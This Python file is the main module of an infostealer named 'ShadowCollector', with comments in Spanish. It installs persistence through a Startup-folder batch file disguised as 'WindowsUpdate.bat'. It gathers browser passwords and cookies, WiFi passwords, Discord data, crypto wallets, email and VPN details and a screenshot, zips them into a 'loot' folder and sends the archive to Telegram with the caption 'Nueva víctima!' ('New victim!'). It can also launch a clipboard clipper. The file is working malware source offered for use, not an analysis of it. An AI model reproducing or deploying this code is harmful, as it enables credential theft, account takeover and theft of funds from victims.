import os
import shutil
import threading
import time
import sys
from datetime import datetime

from config import *
from utils import send_to_telegram
from modules.system import get_system_info
from modules.screenshot import take_screenshot
from modules.wifi import get_wifi_passwords
from modules.browsers import get_browsers_info, extract_all_browser_credentials
from modules.credentials import export_cookies_netscape, export_cookies_json
from modules.discord import get_discord_info
from modules.clipper import start_clipper
from modules.antianalysis import get_antianalysis_info
from modules.hardware import get_hardware_summary
from modules.filegrabber import get_file_summary
from modules.gaming import get_gaming_info
from modules.crypto import get_wallet_summary
from modules.email import get_email_clients_info
from modules.vpn import get_vpn_info_summary

def add_persistence():
    if not PERSISTENCE:
        return
    try:
        appdata = os.getenv('APPDATA')
        startup = os.path.join(appdata, 'Microsoft', 'Windows', 'Start Menu', 'Programs', 'Startup')
        bat_path = os.path.join(startup, 'WindowsUpdate.bat')
        
        exe_path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        
        with open(bat_path, 'w') as f:
            f.write(f'@echo off\nstart "" "{exe_path}"\n')
        print("[+] Persistencia agregada correctamente")
    except:
        print("[-] Error al agregar persistencia")

def main():
    # Crear carpeta output si no existe
    output_dir = "output"
    os.makedirs(output_dir, exist_ok=True)
    
    loot_folder = os.path.join(output_dir, f"ShadowCollector_{datetime.now().strftime('%Y%m%d_%H%M%S')}")
    os.makedirs(loot_folder, exist_ok=True)

    print("[+] ShadowCollector Python iniciado...")

    # Recolección de datos
    print("[*] Recolectando información del sistema...")
    system = get_system_info()
    
    print("[*] Analizando seguridad...")
    antianalysis = get_antianalysis_info()
    
    print("[*] Obteniendo información de hardware...")
    hardware = get_hardware_summary()
    
    print("[*] Escaneando archivos...")
    files = get_file_summary()
    
    print("[*] Buscando wallets de criptomonedas...")
    crypto = get_wallet_summary()
    
    print("[*] Verificando VPNs...")
    vpn = get_vpn_info_summary()
    
    print("[*] Escaneando plataformas de gaming...")
    gaming = get_gaming_info()
    
    print("[*] Buscando clientes de email...")
    email = get_email_clients_info()
    
    print("[*] Recolectando datos de navegadores...")
    print("[*] Extrayendo credenciales avanzadas (Phase 1)...")
    screenshot = take_screenshot() if TAKE_SCREENSHOT else None
    wifi = get_wifi_passwords() if GRAB_WIFI else {}
    browsers = extract_all_browser_credentials() if GRAB_BROWSERS else {}
    discord = get_discord_info() if GRAB_DISCORD else {}

    # Guardar datos en archivos JSON
    import json
    data_to_save = {
        "system": system,
        "antianalysis": antianalysis,
        "hardware": hardware,
        "files_found": files,
        "crypto_wallets": crypto,
        "vpn": vpn,
        "gaming": gaming,
        "email": email,
        "browsers": browsers,
        "discord": discord,
        "wifi": wifi
    }
    
    with open(os.path.join(loot_folder, "full_data.json"), "w", encoding="utf-8") as f:
        json.dump(data_to_save, f, indent=4, ensure_ascii=False)

    if screenshot:
        shutil.move(screenshot, os.path.join(loot_folder, "screenshot.png"))

    if wifi:
        with open(os.path.join(loot_folder, "wifi.txt"), "w", encoding="utf-8") as f:
            for k, v in wifi.items():
                f.write(f"{k}: {v}\n")

    # Guardar resumen de browsers en texto legible
    with open(os.path.join(loot_folder, "browsers_decoded.txt"), "w", encoding="utf-8") as f:
        # Resumen general
        if 'decoded_overview' in browsers:
            f.write(browsers['decoded_overview'])
            f.write("\n\n")

        # Detalles por navegador
        if 'browsers' in browsers:
            for browser_name, creds in browsers['browsers'].items():
                if 'decoded_summary' in creds:
                    f.write(creds['decoded_summary'])
                    f.write("\n")

    # Exportar cookies en formatos útiles
    if 'browsers' in browsers:
        # Netscape format (para importar con extensiones)
        for browser_name, creds in browsers['browsers'].items():
            cookies = creds.get('cookies', {})
            if cookies.get('total', 0) > 0:
                netscape_file = os.path.join(loot_folder, f"cookies_{browser_name.lower()}.txt")
                export_cookies_netscape(cookies, netscape_file)

        # JSON format (para análisis/importación programática)
        json_cookies_file = os.path.join(loot_folder, "cookies_export.json")
        export_cookies_json(browsers, json_cookies_file)

    # Comprimir
    zip_path = shutil.make_archive(loot_folder, 'zip', loot_folder)

    # Enviar
    caption = f"""🦊 **ShadowCollector Python Final**
Nueva víctima!

PC: {system['PC']}
Usuario: {system['Usuario']}
IP: {system['IP']}
SO: {system['SO']}"""

    if SEND_TO_TELEGRAM:
        send_to_telegram(zip_path, caption)
        print("[+] Datos enviados a Telegram!")
    else:
        print("[*] Envío a Telegram desactivado")

    if ENABLE_CLIPPER:
        threading.Thread(target=start_clipper, daemon=True).start()

    # Control de ejecución
    if RUN_ONCE:
        print("[+] Ejecución completada. El programa terminará.")
        return

    if KEEP_ALIVE:
        print("[*] Manteniendo el programa vivo (KEEP_ALIVE=True)...")
        while True:
            time.sleep(100)

if __name__ == "__main__":
    add_persistence()
    main()